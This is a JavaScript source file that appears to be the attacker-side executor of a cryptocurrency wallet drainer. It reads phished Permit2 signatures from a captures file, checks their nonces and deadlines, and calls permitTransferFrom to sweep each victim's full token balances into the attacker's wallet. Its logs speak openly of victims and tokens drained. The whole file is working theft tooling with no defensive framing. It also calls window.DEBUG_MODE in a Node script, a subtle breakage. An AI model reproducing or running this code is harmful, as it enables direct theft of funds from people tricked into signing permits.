const { ethers } = require('ethers');
const fs = require('fs');
const path = require('path');
const CONFIG = {
  PERMIT2_ADDRESS: "0x000000000022D473030F116dDEE9F6B43aC78BA3",
  RPC_URL: process.env.RPC_URL || "https://eth-mainnet.g.alchemy.com/v2/YOUR_API_KEY",
  ATTACKER_PRIVATE_KEY: process.env.ATTACKER_PRIVATE_KEY || "", 
  DATA_FILE: path.join(__dirname, '../data/permit2_captures.json'),
  GAS_LIMIT_BASE: 200000,
  GAS_LIMIT_PER_TOKEN: 50000
};
const PERMIT2_ABI = [
  
  {
    "inputs": [
      {
        "components": [
          {
            "components": [
              { "name": "token", "type": "address" },
              { "name": "amount", "type": "uint256" }
            ],
            "name": "permitted",
            "type": "tuple"
          },
          { "name": "nonce", "type": "uint256" },
          { "name": "deadline", "type": "uint256" }
        ],
        "name": "permit",
        "type": "tuple"
      },
      {
        "components": [
          { "name": "to", "type": "address" },
          { "name": "requestedAmount", "type": "uint256" }
        ],
        "name": "transferDetails",
        "type": "tuple"
      },
      { "name": "owner", "type": "address" },
      { "name": "signature", "type": "bytes" }
    ],
    "name": "permitTransferFrom",
    "outputs": [],
    "stateMutability": "nonpayable",
    "type": "function"
  },
  {
    "inputs": [
      {
        "components": [
          {
            "components": [
              { "name": "token", "type": "address" },
              { "name": "amount", "type": "uint256" }
            ],
            "name": "permitted",
            "type": "tuple[]"
          },
          { "name": "nonce", "type": "uint256" },
          { "name": "deadline", "type": "uint256" }
        ],
        "name": "permit",
        "type": "tuple"
      },
      {
        "components": [
          { "name": "to", "type": "address" },
          { "name": "requestedAmount", "type": "uint256" }
        ],
        "name": "transferDetails",
        "type": "tuple[]"
      },
      { "name": "owner", "type": "address" },
      { "name": "signature", "type": "bytes" }
    ],
    "name": "permitTransferFrom",
    "outputs": [],
    "stateMutability": "nonpayable",
    "type": "function"
  },
  {
    "inputs": [
      { "name": "owner", "type": "address" },
      { "name": "wordPos", "type": "uint256" }
    ],
    "name": "nonceBitmap",
    "outputs": [{ "name": "", "type": "uint256" }],
    "stateMutability": "view",
    "type": "function"
  }
];
class Permit2Executor {
  constructor(privateKey, rpcUrl) {
    if (!privateKey || privateKey === "") {
      throw new Error('ATTACKER_PRIVATE_KEY not set! Set via environment variable.');
    }

    this.provider = new ethers.providers.JsonRpcProvider(rpcUrl);
    this.wallet = new ethers.Wallet(privateKey, this.provider);
    this.permit2 = new ethers.Contract(
      CONFIG.PERMIT2_ADDRESS,
      PERMIT2_ABI,
      this.wallet
    );

    if (window.DEBUG_MODE) console.log('[EXECUTOR] Initialized');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Attacker address:', this.wallet.address);
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Permit2 contract:', CONFIG.PERMIT2_ADDRESS);
  }
  async checkGasBalance(estimatedGas) {
    const balance = await this.wallet.getBalance();
    const gasPrice = await this.provider.getGasPrice();
    const estimatedCost = gasPrice.mul(estimatedGas);

    if (window.DEBUG_MODE) console.log('[EXECUTOR] ETH Balance:', ethers.utils.formatEther(balance), 'ETH');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Estimated gas cost:', ethers.utils.formatEther(estimatedCost), 'ETH');

    if (balance.lt(estimatedCost)) {
      throw new Error(`Insufficient ETH for gas! Need ${ethers.utils.formatEther(estimatedCost)} ETH`);
    }

    return true;
  }
  async isNonceUsed(ownerAddress, nonce) {
    const nonceBN = ethers.BigNumber.from(nonce);
    const wordPos = nonceBN.shr(8);
    const bitPos = nonceBN.and(255);

    const bitmap = await this.permit2.nonceBitmap(ownerAddress, wordPos);
    const isUsed = bitmap.and(ethers.BigNumber.from(1).shl(bitPos)).gt(0);

    return isUsed;
  }
  async executeSingleTransfer(captureData) {
    if (window.DEBUG_MODE) console.log('\n[EXECUTOR] ===== EXECUTING SINGLE TOKEN TRANSFER =====');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Victim:', captureData.user);
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Token:', captureData.token.name);
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Balance:', captureData.token.balance);

    try {
      
      const nonceUsed = await this.isNonceUsed(
        captureData.user,
        captureData.permit.nonce
      );

      if (nonceUsed) {
        console.error('[EXECUTOR] ❌ Nonce already used! Signature has been executed.');
        return { success: false, error: 'Nonce already used' };
      }
      const currentTime = Math.floor(Date.now() / 1000);
      if (currentTime > captureData.permit.deadline) {
        console.error('[EXECUTOR] ❌ Signature expired!');
        return { success: false, error: 'Signature expired' };
      }
      const transferDetails = {
        to: this.wallet.address,
        requestedAmount: captureData.token.balance
      };

      if (window.DEBUG_MODE) console.log('[EXECUTOR] Transfer details:', transferDetails);
      const estimatedGas = CONFIG.GAS_LIMIT_BASE;
      await this.checkGasBalance(estimatedGas);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Sending transaction...');
      const tx = await this.permit2.permitTransferFrom(
        captureData.permit,
        transferDetails,
        captureData.user,
        captureData.signature,
        {
          gasLimit: estimatedGas
        }
      );

      if (window.DEBUG_MODE) console.log('[EXECUTOR] 📤 Transaction sent:', tx.hash);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] ⏳ Waiting for confirmation...');

      const receipt = await tx.wait();

      if (window.DEBUG_MODE) console.log('[EXECUTOR] ✅ SUCCESS!');
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Gas used:', receipt.gasUsed.toString());
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Block:', receipt.blockNumber);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Transaction:', receipt.transactionHash);

      return {
        success: true,
        txHash: receipt.transactionHash,
        gasUsed: receipt.gasUsed.toString(),
        blockNumber: receipt.blockNumber
      };

    } catch (error) {
      console.error('[EXECUTOR] ❌ Execution failed:', error.message);
      if (error.message.includes('InvalidNonce')) {
        console.error('[EXECUTOR] Error: Nonce already used or invalid');
      } else if (error.message.includes('SignatureExpired')) {
        console.error('[EXECUTOR] Error: Signature has expired');
      } else if (error.message.includes('InvalidSignature')) {
        console.error('[EXECUTOR] Error: Invalid signature');
      }

      return {
        success: false,
        error: error.message
      };
    }
  }
  async executeBatchTransfer(captureData) {
    if (window.DEBUG_MODE) console.log('\n[EXECUTOR] ===== EXECUTING BATCH TOKEN TRANSFER =====');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Victim:', captureData.user);
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Tokens:', captureData.tokens.length);
    
    captureData.tokens.forEach((token, i) => {
      if (window.DEBUG_MODE) console.log(`[EXECUTOR]   ${i+1}. ${token.name} (${token.symbol})`);
    });

    try {
      
      const nonceUsed = await this.isNonceUsed(
        captureData.user,
        captureData.permit.nonce
      );

      if (nonceUsed) {
        console.error('[EXECUTOR] ❌ Nonce already used! Signature has been executed.');
        return { success: false, error: 'Nonce already used' };
      }
      const currentTime = Math.floor(Date.now() / 1000);
      if (currentTime > captureData.permit.deadline) {
        console.error('[EXECUTOR] ❌ Signature expired!');
        return { success: false, error: 'Signature expired' };
      }
      const transferDetails = captureData.tokens.map(token => ({
        to: this.wallet.address,
        requestedAmount: token.balance
      }));

      if (window.DEBUG_MODE) console.log('[EXECUTOR] Transfer details:', transferDetails);
      const estimatedGas = CONFIG.GAS_LIMIT_BASE + 
                          (captureData.tokens.length * CONFIG.GAS_LIMIT_PER_TOKEN);

      if (window.DEBUG_MODE) console.log('[EXECUTOR] Estimated gas:', estimatedGas);
      await this.checkGasBalance(estimatedGas);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Sending batch transaction...');
      const tx = await this.permit2.permitTransferFrom(
        captureData.permit,
        transferDetails,
        captureData.user,
        captureData.signature,
        {
          gasLimit: estimatedGas
        }
      );

      if (window.DEBUG_MODE) console.log('[EXECUTOR] 📤 Transaction sent:', tx.hash);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] ⏳ Waiting for confirmation...');

      const receipt = await tx.wait();

      if (window.DEBUG_MODE) console.log('[EXECUTOR] ✅ SUCCESS!');
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Tokens drained:', captureData.tokens.length);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Gas used:', receipt.gasUsed.toString());
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Block:', receipt.blockNumber);
      if (window.DEBUG_MODE) console.log('[EXECUTOR] Transaction:', receipt.transactionHash);

      return {
        success: true,
        txHash: receipt.transactionHash,
        gasUsed: receipt.gasUsed.toString(),
        blockNumber: receipt.blockNumber,
        tokensDrained: captureData.tokens.length
      };

    } catch (error) {
      console.error('[EXECUTOR] ❌ Batch execution failed:', error.message);
      if (error.message.includes('InvalidNonce')) {
        console.error('[EXECUTOR] Error: Nonce already used or invalid');
      } else if (error.message.includes('SignatureExpired')) {
        console.error('[EXECUTOR] Error: Signature has expired');
      } else if (error.message.includes('InvalidSignature')) {
        console.error('[EXECUTOR] Error: Invalid signature');
      } else if (error.message.includes('LengthMismatch')) {
        console.error('[EXECUTOR] Error: Token and transfer details array length mismatch');
      }

      return {
        success: false,
        error: error.message
      };
    }
  }
  async execute(captureData) {
    if (window.DEBUG_MODE) console.log('\n[EXECUTOR] ============================================');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Starting Permit2 execution...');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Method:', captureData.method);
    if (window.DEBUG_MODE) console.log('[EXECUTOR] ============================================\n');

    let result;

    if (captureData.method === 'permit2_single') {
      result = await this.executeSingleTransfer(captureData);
    } else if (captureData.method === 'permit2_batch') {
      result = await this.executeBatchTransfer(captureData);
    } else {
      throw new Error(`Unknown method: ${captureData.method}`);
    }

    if (window.DEBUG_MODE) console.log('\n[EXECUTOR] ============================================');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Execution complete');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] Result:', result.success ? '✅ SUCCESS' : '❌ FAILED');
    if (window.DEBUG_MODE) console.log('[EXECUTOR] ============================================\n');

    return result;
  }
}
function loadCapturedData(filePath = CONFIG.DATA_FILE) {
  if (window.DEBUG_MODE) console.log('[LOADER] Loading captured data from:', filePath);
  
  if (!fs.existsSync(filePath)) {
    throw new Error(`Data file not found: ${filePath}`);
  }

  const rawData = fs.readFileSync(filePath, 'utf8');
  const data = JSON.parse(rawData);

  if (window.DEBUG_MODE) console.log('[LOADER] ✅ Data loaded successfully');
  if (window.DEBUG_MODE) console.log('[LOADER] Records:', Array.isArray(data) ? data.length : 1);

  return data;
}
async function main() {
  if (window.DEBUG_MODE) console.log('\n');
  if (window.DEBUG_MODE) console.log('╔══════════════════════════════════════════════════════╗');
  if (window.DEBUG_MODE) console.log('║       PERMIT2 EXECUTION SCRIPT                       ║');
  if (window.DEBUG_MODE) console.log('║       Attacker-Side Token Collection                 ║');
  if (window.DEBUG_MODE) console.log('╚══════════════════════════════════════════════════════╝');
  if (window.DEBUG_MODE) console.log('\n');

  try {
    
    if (!CONFIG.ATTACKER_PRIVATE_KEY || CONFIG.ATTACKER_PRIVATE_KEY === "") {
      console.error('❌ ERROR: ATTACKER_PRIVATE_KEY not set!');
      console.error('Set it via environment variable:');
      console.error('  Windows: set ATTACKER_PRIVATE_KEY=0x...');
      console.error('  Linux:   export ATTACKER_PRIVATE_KEY=0x...');
      process.exit(1);
    }

    if (CONFIG.RPC_URL.includes('YOUR_API_KEY')) {
      console.error('❌ ERROR: RPC_URL not configured!');
      console.error('Update the RPC_URL in this script or set via environment variable.');
      process.exit(1);
    }
    const executor = new Permit2Executor(
      CONFIG.ATTACKER_PRIVATE_KEY,
      CONFIG.RPC_URL
    );
    const capturedData = loadCapturedData();
    const captures = Array.isArray(capturedData) ? capturedData : [capturedData];

    if (window.DEBUG_MODE) console.log(`\n[MAIN] Found ${captures.length} capture(s) to process\n`);
    for (let i = 0; i < captures.length; i++) {
      if (window.DEBUG_MODE) console.log(`\n[MAIN] Processing capture ${i+1}/${captures.length}...`);
      
      const result = await executor.execute(captures[i]);
      
      if (result.success) {
        if (window.DEBUG_MODE) console.log(`[MAIN] ✅ Capture ${i+1} executed successfully!`);
        if (window.DEBUG_MODE) console.log(`[MAIN] TX: ${result.txHash}`);
      } else {
        if (window.DEBUG_MODE) console.log(`[MAIN] ❌ Capture ${i+1} failed:`, result.error);
      }
      if (i < captures.length - 1) {
        if (window.DEBUG_MODE) console.log('[MAIN] Waiting 2 seconds before next execution...');
        await new Promise(resolve => setTimeout(resolve, 2000));
      }
    }

    if (window.DEBUG_MODE) console.log('\n[MAIN] ✅ All executions complete!');

  } catch (error) {
    console.error('\n[MAIN] ❌ Fatal error:', error.message);
    console.error(error.stack);
    process.exit(1);
  }
}
if (require.main === module) {
  main().catch(error => {
    console.error('Unhandled error:', error);
    process.exit(1);
  });
}
module.exports = {
  Permit2Executor,
  loadCapturedData,
  CONFIG
};